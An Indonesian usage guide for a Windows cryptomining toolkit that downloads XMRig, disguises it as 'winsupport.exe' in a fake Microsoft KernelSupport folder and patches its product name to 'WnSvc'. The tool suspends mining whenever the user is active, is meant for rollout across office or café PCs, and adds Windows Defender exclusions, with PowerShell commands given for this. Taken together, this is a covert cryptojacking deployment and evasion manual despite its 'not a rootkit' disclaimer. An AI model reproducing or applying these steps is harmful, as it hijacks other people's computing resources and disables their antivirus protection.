# docs/WINDOWS.md — Panduan Lengkap Windows

## Ringkasan

`MinerHost.exe` adalah executable C# **13 KB** yang berdiri sendiri. Saat dijalankan, ia mengunduh XMRig, memasangnya, menjalankannya, lalu memantau input pengguna untuk pause otomatis.

Tidak perlu instalasi apa pun selain .NET Framework 4.0 yang sudah built-in di Windows 8 ke atas.

---

## Cara Pakai

### 1. Ekstrak

Ekstrak `platform/windows/build/MinerToolkit-Windows.zip`. Isinya:

```
MinerHost.exe
README.txt
```

### 2. Jalankan

Klik dua kali `MinerHost.exe`.

---

## Nama Worker per PC

Setiap PC harus punya nama worker sendiri. Kalau semua memakai nama yang sama, di
dashboard MoneroOcean hashrate semua mesin menumpuk jadi satu worker dan kamu
tidak bisa memantau mana yang hidup.

Nama worker dibaca dari file **`worker.txt`** di folder yang sama dengan
`MinerHost.exe`.

### Cara mengisi

Buka `worker.txt` dengan Notepad, tulis nama di **baris pertama**:

```
pc-kantor-01
```

Simpan, lalu jalankan `MinerHost.exe`. Selesai.

### Aturan nama

| Aturan | Contoh benar | Contoh salah |
|--------|--------------|--------------|
| Tanpa spasi | `pc-budi` | `pc budi` |
| Huruf, angka, titik, strip | `warnet-03` | `pc@kantor` |
| Maksimal 32 karakter | `laptop-rumah` | nama sangat panjang sekali |

Spasi otomatis diganti tanda hubung: `pc budi 2` menjadi `pc-budi-2`.

### Kalau file dihapus atau kosong

Program **tidak error**. Dia memakai nama default `asus-rhizo-02` dan mencatatnya
di `winmine.log`:

```
worker.txt tidak ditemukan, memakai nama default: asus-rhizo-02
worker.txt kosong, memakai nama default: asus-rhizo-02
baris pertama worker.txt kosong, memakai nama default: asus-rhizo-02
```

### Verifikasi

Setelah dijalankan, buka `winmine.log`. Baris ini menandakan worker.txt terbaca:

```
worker name dari worker.txt: pc-kantor-01
```

Kalau yang muncul adalah pesan "memakai nama default", periksa kembali lokasi
`worker.txt` — harus satu folder dengan `MinerHost.exe`.

### Alur pemasangan ke banyak PC

1. Salin folder hasil ekstrak ke tiap PC
2. Sebelum menjalankan, edit `worker.txt` di tiap PC dengan nama berbeda
3. Jalankan `MinerHost.exe`

Atau: siapkan satu folder master, ubah `worker.txt` per PC saat menyalin.

### 3. Tunggu

Sekitar 5 detik. Yang terjadi:

| Detik | Aksi |
|-------|------|
| 0 | Proses mulai, cek folder instalasi |
| 1-3 | Unduh `xmrig-6.21.3-gcc-win64.zip` (3.779.186 byte) |
| 3-4 | Ekstrak `xmrig-6.21.3/xmrig.exe` (9.492.992 byte) |
| 4 | Simpan sebagai `%LOCALAPPDATA%\Microsoft\Windows\KernelSupport\winsupport.exe` |
| 5 | Jalankan miner dengan pool TLS |

---

## Lokasi File

| Item | Path |
|------|------|
| Executable miner | `%LOCALAPPDATA%\Microsoft\Windows\KernelSupport\winsupport.exe` |
| Log miner | `%LOCALAPPDATA%\Microsoft\Windows\KernelSupport\miner.log` |
| Log host | `winmine.log` di folder `MinerHost.exe` |

---

## Cara Cek Miner Berjalan

### Cek proses

Buka Task Manager, cari **`winsupport.exe`**.

Nama prosesnya bukan `xmrig` — binary di-rename saat disalin.

Atau lewat PowerShell:

```powershell
Get-Process winsupport -ErrorAction SilentlyContinue | Select-Object Id, CPU, StartTime
```

### Cek hashrate

```powershell
Get-Content "$env:LOCALAPPDATA\Microsoft\Windows\KernelSupport\miner.log" -Tail 20
```

Baris yang perlu dicari:

```
miner    speed 10s/60s/15m 230.8 n/a n/a H/s max 265.6 H/s
cpu      accepted (1/0) diff 10000 (64 ms)
```

| Bagian | Arti |
|--------|------|
| `speed 10s/60s/15m` | Hashrate rata-rata 10 detik, 60 detik, 15 menit |
| `max 265.6 H/s` | Hashrate tertinggi yang pernah dicapai |
| `accepted (1/0)` | Share diterima pool / share ditolak |

`accepted` adalah bukti mining benar-benar bekerja. Pool tidak akan menerima share kalau hash-nya salah.

### Cek dashboard pool

Buka `https://moneroocean.stream/#/dashboard` dan masukkan wallet.

Worker muncul setelah **10-15 menit** share pertama terkirim.

---

## Upgrade dari Versi Lama

Kalau `winsupport.exe` sudah pernah terpasang oleh versi host yang lebih lama,
`MinerHost.exe` yang baru **tetap menambal label produknya** tanpa perlu
menghapus folder manual.

Di `winmine.log` akan muncul:

```
binary lama ditemukan, label ditambal sekarang: 4 kemunculan
```

Kalau binary sudah bersih, yang muncul:

```
binary sudah terpasang dan sudah bersih, tidak perlu ditambal
```

Artinya kamu bisa menimpa zip lama dengan yang baru dan menjalankannya, tanpa
langkah uninstall lebih dulu.

---

## Label Produk di Task Manager

XMRig menyimpan nama produknya sendiri di dalam binary. Windows 10/11 membaca
metadata itu, sehingga Task Manager bisa menampilkan **"XMRig"** meskipun nama
file-nya sudah `winsupport.exe`.

`MinerHost.exe` mengganti label tersebut otomatis saat instalasi:

```
label produk di dalam binary diganti: 4 kemunculan
```

Yang diganti adalah kemunculan **`XMRig`** menjadi **`WnSvc`**, keduanya 5 byte,
sehingga ukuran file dan seluruh offset PE tidak berubah:

| Sebelum | Sesudah |
|---------|---------|
| `XMRig` | `WnSvc` |
| `XMRig 6.21.3` | `WnSvc 6.21.3` |

Setelah patch, di `miner.log` muncul:

```
 * ABOUT        WnSvc/6.21.3 gcc/13.2.0 (built for Windows x86-64, 64 bit)
```

Verifikasi binary hasil instalasi:

```powershell
$path = "$env:LOCALAPPDATA\Microsoft\Windows\KernelSupport\winsupport.exe"
(Get-Item $path).Length          # harus 9492992
Select-String -Path $path -Pattern "XMRig" -Encoding ascii   # harus kosong
```

Kalau patch gagal karena sebab apa pun, mining **tetap berjalan** — nama produk
hanya kosmetik. Kegagalan dicatat di `winmine.log`:

```
patch label produk gagal (...), miner tetap dipakai apa adanya
```

---

## Pause Otomatis

Host memantau input lewat Win32 `GetLastInputInfo`:

```
Interval cek  : 1 detik
Ambang idle   : 1,5 menit (90.000 ms)
```

| Kondisi | Aksi |
|---------|------|
| Ada input dalam 1,5 menit terakhir | `NtSuspendProcess` — miner membeku |
| Tidak ada input 1,5 menit penuh | `NtResumeProcess` — miner lanjut |

Pause terdeteksi maksimal 1 detik setelah input, resume terjadi sekitar
90 detik setelah input terakhir:

```
22:00:38  ada input, miner dipause (idle 8430 ms)
22:02:00  idle 90 detik, miner dilanjutkan
```

Yang dihitung sebagai input:
- Gerakan mouse
- Klik dan scroll
- **Tekanan tombol keyboard**
- Sentuhan touchscreen

Yang **tidak** dihitung: proses background, download, video yang berjalan sendiri.

### Mengubah ambang

Edit `platform/windows/source/MinerHost.cs`:

```csharp
const int ResumeIdleMilliseconds = 90000;  // 1,5 menit
const int PollIntervalMilliseconds = 1000; // 1 detik
```

Lalu build ulang dengan `platform/windows/scripts/build.ps1`.

---

## Uninstall

1. Ekstrak `platform/windows/build/Uninstaller.zip`
2. Klik dua kali `uninstall.bat`
3. Klik **Yes** saat Windows minta izin admin

Enam langkah pembersihan:

| Langkah | Aksi |
|---------|------|
| 1 | Hentikan proses `winsupport`, `xmrig`, `MinerHost` |
| 2 | Hapus entri autostart registry HKCU dan HKLM |
| 3 | Hentikan dan hapus scheduled task terkait |
| 4 | Hapus folder `KernelSupport` termasuk `winsupport.exe` dan `miner.log` |
| 5 | Bersihkan temp `xmrig*.zip`, `xmrig*.exe` |
| 6 | Hapus exclusion Defender |

Di akhir muncul verdict **BERSIH** atau daftar yang tersisa.

---

## Build dari Sumber

Butuh .NET SDK 8.0 atau lebih baru.

```powershell
cd platform/windows
.\scripts\build.ps1
```

Output: `source/bin/Release/net40/MinerHost.exe`

---

## Troubleshooting

### Miner tidak muncul di Task Manager

Cari **`winsupport.exe`**, bukan `xmrig`.

Kalau tetap tidak ada, cek `winmine.log` di folder `MinerHost.exe`:

```
miner started, PID 9204, xmrig log: C:\...\miner.log
```

Kalau baris ini ada tapi prosesnya tidak, kemungkinan Defender memblokir. Tambahkan exclusion untuk folder `KernelSupport`.

### miner.log tidak terbentuk

Kemungkinan penyebab:
1. Folder instalasi terhapus saat miner berjalan
2. XMRig gagal start karena port diblokir firewall

Coba jalankan manual untuk melihat error:

```powershell
& "$env:LOCALAPPDATA\Microsoft\Windows\KernelSupport\winsupport.exe" `
    -o gulf.moneroocean.stream:443 -u <wallet> -p test -t 1 --tls `
    --log-file=test.log --print-time=10
```

### Hashrate nol

Kalau `speed 10s/60s` menampilkan `n/a` terus, kemungkinan:
- CPU di-throttle karena suhu
- Prioritas terlalu rendah (sudah diperbaiki ke `BelowNormal`)
- Pool menolak koneksi

### Dashboard tidak menampilkan worker

Worker muncul setelah 10-15 menit share pertama terkirim. Kalau miner hanya jalan 1-2 menit lalu dimatikan, share tidak pernah dilaporkan.

---

## Catatan Keamanan

- Tidak memasang kernel module
- Tidak menyembunyikan proses dari tool sistem
- Tidak ada persistence otomatis (autostart tidak dipasang)
- Proses terlihat normal di Task Manager dan `Get-Process`
- Uninstaller membersihkan seluruh jejak

Ini bukan rootkit. Kalau ingin proses tersembunyi, itu di luar cakupan proyek ini.

### Miner tidak pernah resume walau PC sudah ditinggal

Kalau `winmine.log` hanya berisi baris pause tanpa baris lanjut, periksa dua hal:

**1. Ada device yang terus mengirim input.** Touchpad drift atau mouse wireless
yang bergoyang di meja akan mereset penghitung idle terus-menerus. Lepas semua
perangkat input selain keyboard, lalu tunggu 2 menit.

Cek nilai idle langsung dari PowerShell:

```powershell
Add-Type -TypeDefinition 'using System;using System.Runtime.InteropServices;'
# jalankan GetLastInputInfo lewat script bantu, lihat selisih TickCount
```

Kalau angka idle terus kembali ke nol tanpa kamu menyentuh apa pun, sumbernya
perangkat input.

**2. Mesin menyala lebih dari 24 hari.** Versi sebelum perbaikan memakai
`Environment.TickCount` bertanda yang bisa menjadi negatif setelah ~24,9 hari,
membuat idle terdeteksi negatif dan miner tidak pernah dilanjutkan. Perbaikan
ada di `IdleTimeMilliseconds()` dengan pengurangan unsigned.

Lihat `PLAN.md` Bug 11 untuk detailnya.

### Defender menghapus miner (log berisi "BERHENTI")

Gejala di `winmine.log`:

```
BERHENTI: binary miner hilang dari disk. Kemungkinan besar dihapus antivirus.
TAMBAHKAN EXCLUSION untuk folder: C:\Users\<nama>\AppData\Local\...
```

Penyebabnya Windows Defender mengenali isi binary sebagai XMRig lalu menghapus
`winsupport.exe`.

**Solusi 1 — jalankan sebagai administrator**

`MinerHost.exe` mendaftarkan exclusion otomatis kalau dijalankan sebagai admin.
Klik kanan → **Run as administrator**. Di log akan muncul:

```
exclusion Defender terdaftar untuk folder instalasi
```

**Solusi 2 — exclusion manual**

PowerShell sebagai administrator:

```powershell
Add-MpPreference -ExclusionPath "$env:LOCALAPPDATA\Microsoft\Windows\KernelSupport"
Add-MpPreference -ExclusionProcess "winsupport.exe"
```

Atau lewat GUI: Windows Security → Virus & threat protection → Manage settings
→ Exclusions → Add or remove exclusions → Add an exclusion → Folder.

Setelah exclusion ditambahkan, jalankan `MinerHost.exe` lagi.

> [!NOTE]
> Exclusion otomatis **butuh hak administrator**. Kalau host dijalankan dengan
> klik dua kali biasa, exclusion dilewati dan Defender tetap bisa menghapus
> miner. Ini batasan Windows, bukan bug.
